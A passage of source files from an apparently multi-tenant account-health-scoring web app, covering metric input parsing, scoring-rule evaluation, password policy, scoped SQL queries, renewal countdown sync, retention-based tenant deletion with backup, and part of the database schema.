 * comma would otherwise become 1.2005), 1,2, (500), 1e5.
 */
export function parseNumberText(raw: string, label: string): number {
  const s = raw.trim().replace(/^(rs\.?|inr|usd)\s*/i, "").replace(/[$€£₹\s]/g, "").replace(/%$/, "");
  const sign = s.startsWith("-") ? -1 : 1;
  const body = s.replace(/^[-+]/, "");
  const plain = /^\d+(\.\d+)?$/.test(body) || /^\.\d+$/.test(body);
  const western = /^\d{1,3}(,\d{3})+(\.\d+)?$/.test(body);
  const indian = /^\d{1,2}(,\d{2})*,\d{3}(\.\d+)?$/.test(body);
  if (!plain && !western && !indian) {
    const hint = /^\d{1,3}(\.\d{3})+,\d+$/.test(body) || /^\d+,\d{1,2}$/.test(body)
      ? " (a comma as decimal point is not accepted: write 1200.50)" : "";
    throw new Error(`"${raw.trim()}" is not a valid number for ${label}${hint}`);
  }
  return sign * Number(body.replace(/,/g, ""));
}

/** Parse user / spreadsheet input into a stored value. Returns null for blank, or throws on invalid. */
export function parseMetricInput(m: Pick<Metric, "format" | "options_json" | "name">, input: unknown, formatted?: string): StoredValue | null {
  if (input === null || input === undefined) return null;
  if (typeof input === "string" && input.trim() === "") return null;
  if (isNumericFormat(m.format)) {
    let n: number;
    if (typeof input === "number") {
      n = input;
      // spreadsheet cell formatted as % holds a fraction (0.45 => 45%)
      if (m.format === "percent" && formatted && formatted.trim().endsWith("%")) n = Math.round(n * 100 * 1e6) / 1e6;
    } else {
      n = parseNumberText(String(input), m.name);
    }
    if (!Number.isFinite(n)) throw new Error(`"${String(input)}" is not a valid number for ${m.name}`);
    const [lo, hi] = NUMBER_LIMITS[m.format as "percent" | "number" | "currency"];
    if (n < lo || n > hi)
      throw new Error(`${m.name} must be between ${lo.toLocaleString("en-US")} and ${hi.toLocaleString("en-US")}${m.format === "percent" ? "%" : ""} (got ${String(input).trim()})`);
    return { value_num: n, value_text: null };
  }
  if (m.format === "boolean") {
    const s = String(input).trim().toLowerCase();
    if (["yes", "y", "true", "1"].includes(s)) return { value_num: 1, value_text: null };
    if (["no", "n", "false", "0"].includes(s)) return { value_num: 0, value_text: null };
    throw new Error(`"${String(input)}" is not Yes/No for ${m.name}`);
  }
  // picklist
  const s = String(input).trim();
  const opts = metricOptions(m);
  const match = opts.find((o) => o.toLowerCase() === s.toLowerCase());
  if (!match) throw new Error(`"${s}" is not an allowed option for ${m.name} (${opts.join(", ")})`);
  return { value_num: null, value_text: match };
}

export function formatMetricValue(m: Pick<Metric, "format">, v: StoredValue | null | undefined): string {
  if (!v) return "—";
  switch (m.format) {
    case "percent":
      return v.value_num == null ? "—" : `${round(v.value_num)}%`;
    case "currency":
      return v.value_num == null ? "—" : `$${v.value_num.toLocaleString("en-US", { maximumFractionDigits: 2 })}`;
    case "number":
      return v.value_num == null ? "—" : `${round(v.value_num)}`;
    case "boolean":
      return v.value_num == null ? "—" : v.value_num ? "Yes" : "No";
    default:
      return v.value_text ?? "—";
  }
}

/** Raw editable string for inputs */
export function rawMetricValue(m: Pick<Metric, "format">, v: StoredValue | null | undefined): string {
  if (!v) return "";
  if (m.format === "boolean") return v.value_num == null ? "" : v.value_num ? "Yes" : "No";
  if (m.format === "picklist") return v.value_text ?? "";
  return v.value_num == null ? "" : String(v.value_num);
}

function round(n: number) {
  return Math.round(n * 100) / 100;
}

// ---------- rule evaluation (pure) ----------

export function compareCond(
  m: Pick<Metric, "format" | "options_json">,
  v: StoredValue | undefined,
  cmp: Comparator,
  value: string,
  value2?: string
): boolean {
  if (!v) return false; // missing data never fires a rule
  if (isNumericFormat(m.format)) {
    const x = v.value_num;
    const a = Number(value);
    if (x == null || !Number.isFinite(a)) return false;
    switch (cmp) {
      case "<": return x < a;
      case "<=": return x <= a;
      case ">": return x > a;
      case ">=": return x >= a;
      case "==": return x === a;
      case "!=": return x !== a;
      case "between": {
        const b = Number(value2);
        if (!Number.isFinite(b)) return false;
        return x >= Math.min(a, b) && x <= Math.max(a, b);
      }
    }
  }
  let actual: string | null;
  let expected: string;
  if (m.format === "boolean") {
    actual = v.value_num == null ? null : v.value_num ? "yes" : "no";
    expected = ["yes", "true", "1"].includes(value.toLowerCase()) ? "yes" : "no";
  } else {
    actual = v.value_text?.toLowerCase() ?? null;
    expected = value.toLowerCase();
  }
  if (actual == null) return false;
  if (cmp === "==") return actual === expected;
  if (cmp === "!=") return actual !== expected;
  return false;
}

export function evalNode(node: ConditionNode, metrics: Map<number, Metric>, values: Map<number, StoredValue>): boolean {
  if (node.type === "group") {
    if (node.children.length === 0) return false;
    return node.op === "AND"
      ? node.children.every((c) => evalNode(c, metrics, values))
      : node.children.some((c) => evalNode(c, metrics, values));
  }
  const m = metrics.get(node.metricId);
  if (!m) return false;
  return compareCond(m, values.get(node.metricId), node.cmp, node.value, node.value2);
}

export function describeNode(node: ConditionNode, metrics: Map<number, Metric>, top = true): string {
  if (node.type === "group") {
    const inner = node.children.map((c) => describeNode(c, metrics, false)).join(` ${node.op} `);
    return top || node.children.length < 2 ? inner : `(${inner})`;
  }
  const m = metrics.get(node.metricId);
  const name = m?.name ?? `[deleted metric #${node.metricId}]`;
  const fmt = (s: string) =>
    m?.format === "percent" ? `${s}%` : m?.format === "currency" ? `$${s}` : m && !isNumericFormat(m.format) ? `"${s}"` : s;
  if (node.cmp === "between") return `${name} between ${fmt(node.value)} and ${fmt(node.value2 ?? "")}`;
  return `${name} ${node.cmp} ${fmt(node.value)}`;
}

export function nodeMetricIds(node: ConditionNode, acc: Set<number> = new Set()): Set<number> {
  if (node.type === "group") node.children.forEach((c) => nodeMetricIds(c, acc));
  else acc.add(node.metricId);
  return acc;
}
```

### lib/password-policy.ts

20 lines

```ts
// Password policy shared by client inputs and server actions (no server-only imports).

export const PASSWORD_POLICY_MESSAGE =
  "Password must be at least 8 characters long and include at least one uppercase letter, one number, and one special character.";

export const PASSWORD_RULES: { id: string; label: string; test: (pw: string) => boolean }[] = [
  { id: "length", label: "At least 8 characters", test: (pw) => pw.length >= 8 },
  { id: "upper", label: "At least 1 uppercase letter (A-Z)", test: (pw) => /[A-Z]/.test(pw) },
  { id: "number", label: "At least 1 number (0-9)", test: (pw) => /[0-9]/.test(pw) },
  { id: "special", label: "At least 1 special character (e.g. !@#$%^&*)", test: (pw) => /[^A-Za-z0-9\s]/.test(pw) },
];

export function isStrongPassword(pw: string): boolean {
  return PASSWORD_RULES.every((r) => r.test(pw));
}

/** Returns the policy error message, or null when the password is acceptable. */
export function passwordPolicyError(pw: string): string | null {
  return isStrongPassword(pw) ? null : PASSWORD_POLICY_MESSAGE;
}
```

### lib/plans.ts

18 lines

```ts
/** Shared by client and server. OBS-0007: each plan tier allows a range of seats. */
export const PLAN_SEATS: Record<string, readonly [min: number, max: number]> = {
  Starter: [1, 9],
  Growth: [10, 99],
  Enterprise: [100, 100000],
};

/** Error message when `seats` is outside the tier's range, else null (unknown legacy tiers are not checked). */
export function planSeatError(plan: string, seats: number): string | null {
  const r = PLAN_SEATS[plan];
  if (!r || (seats >= r[0] && seats <= r[1])) return null;
  return `Seat limit for ${plan} must be ${r[0].toLocaleString("en-IN")} to ${r[1] === 100000 ? "100,000" : r[1].toLocaleString("en-IN")}.`;
}

export const planRangeLabel = (plan: string) => {
  const r = PLAN_SEATS[plan];
  return r ? (r[1] >= 100000 ? `${r[0]}+ seats` : `${r[0]}–${r[1]} seats`) : "";
};
```

### lib/queries.ts

131 lines

```ts
import "server-only";
import { db } from "./db";
import { accountScope } from "./scope";
import { canEditMetric, tenantMetrics } from "./accounts";
import { metricOptions, type StoredValue } from "./metric-utils";
import type { TenantCtx } from "./auth";
import type { Account, Metric } from "./types";
import type { MetricLite } from "@/components/metric-input";
import { statusFromParam } from "./status";
import { buSubtreeSql, buTree } from "./bu";
import { addDays, todayIn } from "./dates";

export type AccountRow = Account & {
  owner_name: string | null; bu_name: string | null;
  /** customer hierarchy context (parent name is shown read-only even when the parent itself is not visible) */
  parent_name: string | null; parent_owner_id: number | null; parent_dimension: string | null;
  /** number of Child accounts linked under this one in the tenant */
  child_count: number;
};

/**
 * status: green | amber | red | unscored ("yellow" still accepted); bu: internal unit id (rolls up child units)
 * or "none"; renewal: "<N>d" = renewing between today and today + N days;
 * hier: parent | child | standalone (customer account hierarchy); family: parent account id = that Parent + its Children.
 */
export interface AccountFilters { q?: string; status?: string; owner?: string; bu?: string; role?: string; renewal?: string; hier?: string; family?: string; rollup?: string }

export const ACCOUNT_SELECT = `SELECT a.*, o.name owner_name, b.name bu_name,
       p.name parent_name, p.owner_id parent_owner_id, p.child_dimension_type parent_dimension,
       (SELECT COUNT(*) FROM accounts c WHERE c.tenant_id = a.tenant_id AND c.parent_account_id = a.id) child_count
     FROM accounts a
     LEFT JOIN users o ON o.id = a.owner_id LEFT JOIN business_units b ON b.id = a.bu_id
     LEFT JOIN accounts p ON p.id = a.parent_account_id AND p.tenant_id = a.tenant_id`;

/** "90d" -> 90 (1..3650), else null */
export function renewalDays(p: string | undefined): number | null {
  const m = /^(\d{1,4})d?$/i.exec((p ?? "").trim());
  const n = m ? Number(m[1]) : NaN;
  return n >= 1 && n <= 3650 ? n : null;
}

export function scopedAccounts(ctx: TenantCtx, f: AccountFilters = {}): AccountRow[] {
  const s = accountScope(ctx);
  const where = [s.where];
  const params: (string | number)[] = [...s.params];
  if (f.q) { where.push("a.name LIKE ?"); params.push(`%${f.q}%`); }
  const st = statusFromParam(f.status);
  if (st === "unscored") where.push("a.status IS NULL");
  else if (st) { where.push("a.status = ?"); params.push(st); }
  if (f.owner === "none") where.push("a.owner_id IS NULL");
  else if (f.owner) { where.push("a.owner_id = ?"); params.push(Number(f.owner)); }
  if (f.bu === "none") where.push("a.bu_id IS NULL");
  else if (f.bu && Number(f.bu)) { const s = buSubtreeSql("a.bu_id", ctx.tenant.id, Number(f.bu)); where.push(s.sql); params.push(...s.params); }
  const rd = renewalDays(f.renewal);
  if (rd != null) {
    const today = todayIn(); // calendar date in India, not UTC
    where.push("a.renewal_date >= ? AND a.renewal_date <= ?");
    params.push(today, addDays(today, rd));
  }
  if (f.role) { where.push("o.role_id = ?"); params.push(Number(f.role)); }
  const hasKids = "EXISTS (SELECT 1 FROM accounts c WHERE c.tenant_id = a.tenant_id AND c.parent_account_id = a.id)";
  if (f.hier === "parent") where.push(`a.parent_account_id IS NULL AND ${hasKids}`);
  else if (f.hier === "child") where.push("a.parent_account_id IS NOT NULL");
  else if (f.hier === "standalone") where.push(`a.parent_account_id IS NULL AND NOT ${hasKids}`);
  if (f.family && Number(f.family)) { where.push("(a.id = ? OR a.parent_account_id = ?)"); params.push(Number(f.family), Number(f.family)); }
  return db().prepare(
    `${ACCOUNT_SELECT}
     WHERE ${where.join(" AND ")}
     ORDER BY CASE a.status WHEN 'red' THEN 0 WHEN 'yellow' THEN 1 WHEN 'green' THEN 2 ELSE 3 END, a.score ASC, a.name`
  ).all(...params) as AccountRow[];
}

export interface ParentOption { id: number; name: string; owner_id: number | null; owner_name: string | null; dimension: string | null; segments: string[] }

/** Top-level accounts the actor can see, eligible as a Parent (optionally excluding one account). */
export function parentOptions(ctx: TenantCtx, excludeId?: number): ParentOption[] {
  const s = accountScope(ctx);
  const rows = db().prepare(
    `SELECT a.id, a.name, a.owner_id, o.name owner_name, a.child_dimension_type dimension,
            (SELECT GROUP_CONCAT(DISTINCT c.child_segment_label) FROM accounts c
              WHERE c.tenant_id = a.tenant_id AND c.parent_account_id = a.id AND c.child_segment_label IS NOT NULL) segs
     FROM accounts a LEFT JOIN users o ON o.id = a.owner_id
     WHERE ${s.where} AND a.parent_account_id IS NULL AND a.id != ?
     ORDER BY a.name COLLATE NOCASE`
  ).all(...s.params, excludeId ?? -1) as (Omit<ParentOption, "segments"> & { segs: string | null })[];
  return rows.map(({ segs, ...r }) => ({ ...r, segments: segs ? segs.split(",") : [] }));
}

/** Top-level accounts with at least one child in the tenant, visible to the actor (for the Parent Family filter). */
export function parentFamilies(ctx: TenantCtx): { id: number; name: string; n: number }[] {
  const s = accountScope(ctx);
  return db().prepare(
    `SELECT a.id, a.name, (SELECT COUNT(*) FROM accounts c WHERE c.tenant_id = a.tenant_id AND c.parent_account_id = a.id) n
     FROM accounts a WHERE ${s.where} AND a.parent_account_id IS NULL
       AND EXISTS (SELECT 1 FROM accounts c WHERE c.tenant_id = a.tenant_id AND c.parent_account_id = a.id)
     ORDER BY a.name COLLATE NOCASE`
  ).all(...s.params) as { id: number; name: string; n: number }[];
}

export function metricLites(ctx: TenantCtx, metrics: Metric[] = tenantMetrics(ctx.tenant.id)): MetricLite[] {
  return metrics.map((m) => ({ id: m.id, name: m.name, format: m.format, options: metricOptions(m), editable: canEditMetric(ctx, m), editable_by: m.editable_by }));
}

export type ValueRow = StoredValue & { account_id: number; metric_id: number; updated_at: string; source: string; updated_by_name: string | null };

export function valuesByAccount(tenantId: number, accountIds: number[]): Map<number, Map<number, ValueRow>> {
  const out = new Map<number, Map<number, ValueRow>>();
  if (!accountIds.length) return out;
  // chunk to stay under SQLite variable limits
  for (let i = 0; i < accountIds.length; i += 500) {
    const chunk = accountIds.slice(i, i + 500);
    const rows = db().prepare(
      `SELECT v.*, u.name updated_by_name FROM metric_values v LEFT JOIN users u ON u.id = v.updated_by
       WHERE v.tenant_id = ? AND v.account_id IN (${chunk.map(() => "?").join(",")})`
    ).all(tenantId, ...chunk) as ValueRow[];
    for (const r of rows) {
      if (!out.has(r.account_id)) out.set(r.account_id, new Map());
      out.get(r.account_id)!.set(r.metric_id, r);
    }
  }
  return out;
}

export function lookups(tenantId: number) {
  return {
    users: db().prepare("SELECT id, name, email, status FROM users WHERE tenant_id = ? ORDER BY name").all(tenantId) as { id: number; name: string; email: string; status: string }[],
    /** tree order; `label` is indented for dropdowns, `name` stays the plain unit name */
    bus: buTree(tenantId).map((b) => ({ id: b.id, name: b.name, label: b.label, depth: b.depth })),
    roles: db().prepare("SELECT id, name FROM roles WHERE tenant_id = ? ORDER BY name").all(tenantId) as { id: number; name: string }[],
  };
}
```

### lib/renewal-sync.ts

70 lines

```ts
import "server-only";
import { db } from "./db";
import { todayIn } from "./dates";
import { daysUntil, isDaysToRenewal } from "./renewal";
import { recalcAccountsAsync } from "./scoring";

/**
 * Keeps the "Days to Renewal" metric equal to the days left until each account's renewal date, counted
 * from today in India. It used to be a typed-in number that never counted down, while scoring rules
 * (e.g. "renewal within 90 days") read it. Accounts without a renewal date keep whatever was typed;
 * accounts with one cannot be typed over (see renewalDrivenDate).
 * Returns the ids of accounts whose value changed: the caller rescores them.
 */
/** The company's Days to Renewal metric (the one the countdown fills in), if it has one. */
function countdownMetric(tenantId: number) {
  return (db().prepare("SELECT id, name, format FROM metrics WHERE tenant_id = ? ORDER BY sort_order, id").all(tenantId) as { id: number; name: string; format: string }[])
    .find(isDaysToRenewal);
}

/**
 * Days to Renewal has ONE source per account: while the account has a Renewal Date the value is
 * always the countdown and cannot be typed over (a typed value used to be accepted, logged, and
 * silently replaced a moment later). Returns that Renewal Date when `metricId` is the countdown
 * metric and the account has one; null when a typed value is allowed (no Renewal Date).
 */
export function renewalDrivenDate(tenantId: number, accountId: number, metricId: number): string | null {
  if (countdownMetric(tenantId)?.id !== metricId) return null;
  const a = db().prepare("SELECT renewal_date FROM accounts WHERE id = ? AND tenant_id = ?").get(accountId, tenantId) as { renewal_date: string | null } | undefined;
  return a?.renewal_date && daysUntil(a.renewal_date) != null ? a.renewal_date : null;
}

export function syncRenewalCountdown(tenantId: number, accountIds?: number[], now = new Date()): number[] {
  const metric = countdownMetric(tenantId);
  if (!metric) return [];
  const rows = db().prepare(
    `SELECT a.id, a.renewal_date, v.value_num FROM accounts a
     LEFT JOIN metric_values v ON v.account_id = a.id AND v.metric_id = ?
     WHERE a.tenant_id = ? AND a.renewal_date IS NOT NULL`
  ).all(metric.id, tenantId) as { id: number; renewal_date: string; value_num: number | null }[];
  const only = accountIds ? new Set(accountIds) : null;
  const upsert = db().prepare(
    `INSERT INTO metric_values (tenant_id, account_id, metric_id, value_num, value_text, source, updated_by, updated_at)
     VALUES (?, ?, ?, ?, NULL, 'renewal_date', NULL, datetime('now'))
     ON CONFLICT(account_id, metric_id) DO UPDATE SET value_num = excluded.value_num, value_text = NULL,
       source = excluded.source, updated_by = NULL, updated_at = excluded.updated_at`
  );
  const changed: number[] = [];
  db().transaction(() => {
    for (const r of rows) {
      if (only && !only.has(r.id)) continue;
      const days = daysUntil(r.renewal_date, now);
      if (days == null || days === r.value_num) continue;
      upsert.run(tenantId, r.id, metric.id, days);
      changed.push(r.id);
    }
  })();
  return changed;
}

/** Once per India calendar day per company (on its first request of the day): count every renewal down. */
export function ensureDailyRenewalCountdown(tenantId: number, now = new Date()) {
  const key = `renewal_countdown:${tenantId}`;
  const today = todayIn(undefined, now);
  const last = db().prepare("SELECT value FROM app_meta WHERE key = ?").get(key) as { value: string } | undefined;
  if (last?.value === today) return;
  db().prepare("INSERT INTO app_meta (key, value) VALUES (?, ?) ON CONFLICT(key) DO UPDATE SET value = excluded.value").run(key, today);
  const changed = syncRenewalCountdown(tenantId, undefined, now);
  // rescored in the background, in slices, so this request and other companies are not held up
  if (changed.length) recalcAccountsAsync(tenantId, changed).catch((e) => console.error(`[renewal countdown] company ${tenantId}:`, e));
}
```

### lib/renewal.ts

28 lines

```ts
/** Shared by client and server. */
import { APP_TIME_ZONE, daysBetween, todayIn } from "./dates";

/** Metric that holds the "Days to Renewal" number (matched by name, any tenant). */
export const DAYS_TO_RENEWAL_RE = /^\s*days?\s*(to|until|till)\s*renewal\s*$/i;

/** True for the metric the renewal countdown keeps in step with the Renewal Date (a plain number metric). */
export const isDaysToRenewal = (m: { name: string; format: string }) => m.format === "number" && DAYS_TO_RENEWAL_RE.test(m.name);

/** "in 120 days", "today", "passed 5 days ago" */
export function renewalCountdownText(days: number): string {
  if (days === 0) return "renews today";
  if (days > 0) return `in ${days} day${days === 1 ? "" : "s"}`;
  return `passed ${-days} day${days === -1 ? "" : "s"} ago`;
}

/** Why a Days to Renewal value was not taken as typed. */
export const RENEWAL_DRIVEN_MSG = "Days to Renewal is counted from the account's Renewal Date. Change the Renewal Date to change it.";

/**
 * Calendar days from today to a YYYY-MM-DD renewal date. "Today" is the date in the company's time
 * zone (India), whatever the server's or the browser's clock is set to. Negative once the date has passed.
 */
export function daysUntil(isoDate: string | null | undefined, now: Date = new Date(), timeZone: string = APP_TIME_ZONE): number | null {
  const s = (isoDate ?? "").trim();
  if (!/^\d{4}-\d{2}-\d{2}$/.test(s)) return null;
  return daysBetween(todayIn(timeZone, now), s);
}
```

### lib/retention.ts

126 lines

```ts
import "server-only";
import fs from "node:fs";
import path from "node:path";
import { spawnSync } from "node:child_process";
import { DATA_DIR, db } from "./db";

/**
 * OBS-0009: data retention for companies.
 * - At onboarding (and on the company page) the Super Admin sets how many days a company may stay
 *   suspended before its data is deleted (`retention_days`, per the client's agreement; blank = kept
 *   until deleted by hand).
 * - Suspending records `suspended_at`; reactivating clears it.
 * - Every deletion, automatic or "delete now", first takes a verified backup of the whole database
 *   (scripts/backup.mjs) into data/archives/<company>-<time>/, plus deleted-data.json listing what
 *   was removed. If the backup fails, nothing is deleted.
 * - Then the company and all its data go: users, sessions, accounts, metrics, rules, history, its
 *   company audit log, and its users' uploaded photos. One platform audit entry (not tied to the
 *   company, so it survives) records who, when, why and where the archive is.
 */

export const ARCHIVE_DIR = path.join(DATA_DIR, "archives");
/** tables that hold a company's data (all have tenant_id), for the list of what was deleted */
const TENANT_TABLES = [
  "users", "roles", "business_units", "accounts", "metrics", "metric_values", "rules", "score_history",
  "user_bu_grants", "user_account_grants", "audit_log",
] as const;

export interface PurgeResult { ok: true; archive: string; counts: Record<string, number> }
export interface PurgeError { ok: false; error: string }

const stamp = () => new Date().toISOString().replace(/[:.]/g, "-");
const slugOf = (s: string) => s.toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/^-|-$/g, "").slice(0, 40) || "company";

/** Date (ISO) when a suspended company's data is due for deletion, or null. */
export function deletionDue(t: { status: string; suspended_at: string | null; retention_days: number | null }): string | null {
  if (t.status !== "suspended" || !t.suspended_at || t.retention_days == null) return null;
  const at = Date.parse(t.suspended_at.includes("T") ? t.suspended_at : t.suspended_at.replace(" ", "T") + "Z");
  return new Date(at + t.retention_days * 864e5).toISOString();
}

/**
 * A verified backup of the whole database (and uploads) into data/archives/<label>-<time>/ before
 * anything is deleted. Callers must not delete when this returns ok: false.
 */
export function backupBeforeDeletion(label: string): { ok: true; archive: string; folder: string } | PurgeError {
  const archive = path.join(ARCHIVE_DIR, `${label}-${stamp()}`);
  const dbPath = (db() as unknown as { name: string }).name;
  const run = spawnSync(process.execPath, [path.join(process.cwd(), "scripts", "backup.mjs")], {
    cwd: process.cwd(), encoding: "utf8", timeout: 10 * 60_000,
    env: { ...process.env, RETENTIA_DB_PATH: dbPath, RETENTIA_BACKUP_DIR: archive, RETENTIA_BACKUP_KEEP: "1", RETENTIA_BACKUP_COPY_TO: process.env.RETENTIA_BACKUP_COPY_TO ?? "" },
  });
  let folder: string | undefined;
  try { folder = fs.readdirSync(archive).find((n) => n.startsWith("backup-")); } catch { /* no folder = failed */ }
  if (run.status !== 0 || !folder) {
    return { ok: false, error: `Nothing was deleted: the backup before deletion failed. ${(run.stderr || run.stdout || "").trim().slice(-300)}` };
  }
  return { ok: true, archive, folder };
}

/** Removes a deleted user's uploaded photo(s). */
export function removeUserUploads(userIds: number[]) {
  const avatars = path.join(DATA_DIR, "uploads", "avatars");
  if (!fs.existsSync(avatars) || !userIds.length) return;
  const prefixes = userIds.map((id) => `u${id}-`);
  for (const f of fs.readdirSync(avatars)) if (prefixes.some((p) => f.startsWith(p))) fs.rmSync(path.join(avatars, f), { force: true });
}

/** Back up, then delete one company and everything in it. */
export function purgeTenant(
  tenantId: number,
  actor: { id: number | null; email: string },
  reason: "retention" | "manual",
): PurgeResult | PurgeError {
  const d = db();
  const t = d.prepare("SELECT * FROM tenants WHERE id = ?").get(tenantId) as { id: number; name: string; slug: string } | undefined;
  if (!t) return { ok: false, error: "Company not found." };

  // 1. what is about to be deleted (kept with the archive; the basis for a destruction certificate later)
  const counts: Record<string, number> = {};
  for (const tb of TENANT_TABLES) counts[tb] = (d.prepare(`SELECT COUNT(*) n FROM ${tb} WHERE tenant_id = ?`).get(tenantId) as { n: number }).n;
  const users = d.prepare("SELECT id, name, email, status FROM users WHERE tenant_id = ? ORDER BY id").all(tenantId) as { id: number; name: string; email: string; status: string }[];
  const accounts = d.prepare("SELECT name FROM accounts WHERE tenant_id = ? ORDER BY name").all(tenantId) as { name: string }[];

  // 2. verified backup first; no backup, no deletion
  const b = backupBeforeDeletion(slugOf(t.name));
  if (!b.ok) return b;
  const { archive, folder: backupFolder } = b;
  const when = new Date().toISOString();
  fs.writeFileSync(path.join(archive, "deleted-data.json"), JSON.stringify({
    company: { id: t.id, name: t.name, slug: t.slug }, deleted_at: when, deleted_by: actor.email, reason,
    backup: backupFolder, rows_deleted: counts, users, accounts: accounts.map((a) => a.name),
  }, null, 1));

  // 3. delete (foreign keys cascade from tenants to every tenant table and from users to sessions)
  d.transaction(() => {
    d.prepare("DELETE FROM sessions WHERE user_id IN (SELECT id FROM users WHERE tenant_id = ?)").run(tenantId);
    d.prepare("UPDATE sessions SET impersonate_tenant_id = NULL WHERE impersonate_tenant_id = ?").run(tenantId);
    d.prepare("DELETE FROM tenants WHERE id = ?").run(tenantId);
    d.prepare(
      "INSERT INTO audit_log (scope, tenant_id, actor_id, actor_email, action, details) VALUES ('platform', NULL, ?, ?, ?, ?)"
    ).run(actor.id, actor.email, reason === "retention" ? "tenant.purge.retention" : "tenant.purge.manual", JSON.stringify({
      company: t.name, users: users.length, accounts: accounts.length, rows: counts, archive: path.relative(DATA_DIR, archive),
    }));
  })();

  // 4. the deleted users' uploaded photos
  removeUserUploads(users.map((u) => u.id));
  return { ok: true, archive, counts };
}

/** Deletes every suspended company whose retention period has passed. Returns how many. */
export function runRetention(now = Date.now()): { purged: string[]; failed: string[] } {
  const due = (db().prepare("SELECT id, name, status, suspended_at, retention_days FROM tenants WHERE status = 'suspended'").all() as
    { id: number; name: string; status: string; suspended_at: string | null; retention_days: number | null }[])
    .filter((t) => { const at = deletionDue(t); return at != null && Date.parse(at) <= now; });
  const purged: string[] = [], failed: string[] = [];
  for (const t of due) {
    const r = purgeTenant(t.id, { id: null, email: "system (retention schedule)" }, "retention");
    (r.ok ? purged : failed).push(t.name);
    if (!r.ok) {
      db().prepare("INSERT INTO audit_log (scope, tenant_id, actor_id, actor_email, action, details) VALUES ('platform', ?, NULL, ?, 'tenant.purge.failed', ?)")
        .run(t.id, "system (retention schedule)", r.error);
    }
  }
  return { purged, failed };
}
```

### lib/schema.sql

245 lines

```sql
PRAGMA foreign_keys = ON;

CREATE TABLE IF NOT EXISTS platform_settings (
  id INTEGER PRIMARY KEY CHECK (id = 1),
  brand_name TEXT NOT NULL DEFAULT 'Retentia',
  brand_domain TEXT NOT NULL DEFAULT 'platform.io'
);

CREATE TABLE IF NOT EXISTS tenants (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  name TEXT NOT NULL,
  slug TEXT NOT NULL UNIQUE,
  status TEXT NOT NULL DEFAULT 'active' CHECK (status IN ('active','suspended')),
  plan_tier TEXT NOT NULL DEFAULT 'Starter',
  seat_limit INTEGER NOT NULL DEFAULT 10,
  report_schedule TEXT NOT NULL DEFAULT 'weekly' CHECK (report_schedule IN ('daily','weekly','monthly')),
  base_score INTEGER NOT NULL DEFAULT 100,
  green_min INTEGER NOT NULL DEFAULT 70,
  yellow_min INTEGER NOT NULL DEFAULT 40,
  renewal_window_days INTEGER NOT NULL DEFAULT 90,
  stale_days INTEGER NOT NULL DEFAULT 30,
  created_at TEXT NOT NULL DEFAULT (datetime('now')),
  -- data retention (OBS-0009): days a company may stay suspended before its data is deleted (NULL = keep)
  retention_days INTEGER,
  suspended_at TEXT
);

CREATE TABLE IF NOT EXISTS roles (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  name TEXT NOT NULL,
  UNIQUE (tenant_id, name)
);

CREATE TABLE IF NOT EXISTS business_units (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  name TEXT NOT NULL,
  -- hierarchy + metadata (older databases get these via additive migration in lib/db.ts)
  parent_bu_id INTEGER REFERENCES business_units(id) ON DELETE SET NULL,
  country TEXT,
  industry_sector TEXT,
  UNIQUE (tenant_id, name)
);

-- tenant_id NULL + is_super_admin = 1 => platform super admin
CREATE TABLE IF NOT EXISTS users (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER REFERENCES tenants(id) ON DELETE CASCADE,
  email TEXT NOT NULL UNIQUE COLLATE NOCASE,
  name TEXT NOT NULL,
  password_hash TEXT NOT NULL,
  is_super_admin INTEGER NOT NULL DEFAULT 0,
  is_company_admin INTEGER NOT NULL DEFAULT 0,
  role_id INTEGER REFERENCES roles(id) ON DELETE SET NULL,
  bu_id INTEGER REFERENCES business_units(id) ON DELETE SET NULL,
  reports_to INTEGER REFERENCES users(id) ON DELETE SET NULL,
  status TEXT NOT NULL DEFAULT 'active' CHECK (status IN ('active','disabled')),
  created_at TEXT NOT NULL DEFAULT (datetime('now')),
  -- profile (older databases get these via additive migration in lib/db.ts)
  designation TEXT,
  joining_date TEXT,
  date_of_birth TEXT,
  gender TEXT,
  country TEXT,
  avatar_url TEXT,
  -- 1 = must choose a new password at next sign-in (new accounts, admin resets, published defaults)
  must_change_password INTEGER NOT NULL DEFAULT 0,
  -- authenticator-app (TOTP) sign-in, required for the Super Admin
  mfa_secret TEXT,
  mfa_enabled INTEGER NOT NULL DEFAULT 0,
  mfa_last_step INTEGER
);
CREATE INDEX IF NOT EXISTS idx_users_tenant ON users(tenant_id);
CREATE INDEX IF NOT EXISTS idx_users_reports_to ON users(reports_to);

CREATE TABLE IF NOT EXISTS sessions (
  token TEXT PRIMARY KEY,
  user_id INTEGER NOT NULL REFERENCES users(id) ON DELETE CASCADE,
  impersonate_tenant_id INTEGER REFERENCES tenants(id) ON DELETE SET NULL,
  expires_at TEXT NOT NULL,
  last_activity TEXT,
  -- NULL = fully signed in; 'password' = must set a new password first; 'mfa' = Super Admin code still needed
  stage TEXT
);

-- failed sign-in counters and temporary locks, keyed 'email:<address>' or 'ip:<address>'
CREATE TABLE IF NOT EXISTS login_attempts (
  key TEXT PRIMARY KEY,
  fails INTEGER NOT NULL,
  window_start TEXT NOT NULL,
  locked_until TEXT
);

-- one-off maintenance steps that have already run on this database
CREATE TABLE IF NOT EXISTS app_meta (
  key TEXT PRIMARY KEY,
  value TEXT NOT NULL
);

CREATE TABLE IF NOT EXISTS accounts (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  name TEXT NOT NULL,
  owner_id INTEGER REFERENCES users(id) ON DELETE SET NULL,
  bu_id INTEGER REFERENCES business_units(id) ON DELETE SET NULL,
  renewal_date TEXT,
  score REAL,
  status TEXT CHECK (status IN ('green','yellow','red')),
  explain_json TEXT,
  scored_at TEXT,
  created_at TEXT NOT NULL DEFAULT (datetime('now')),
  updated_at TEXT NOT NULL DEFAULT (datetime('now')),
  -- customer account hierarchy (older databases get these via additive migration in lib/db.ts;
  -- the (tenant_id, parent_account_id) index is created there too).
  -- NULL parent = top-level (standalone or Parent) account; otherwise a Child of that account, same tenant.
  parent_account_id INTEGER REFERENCES accounts(id) ON DELETE SET NULL,
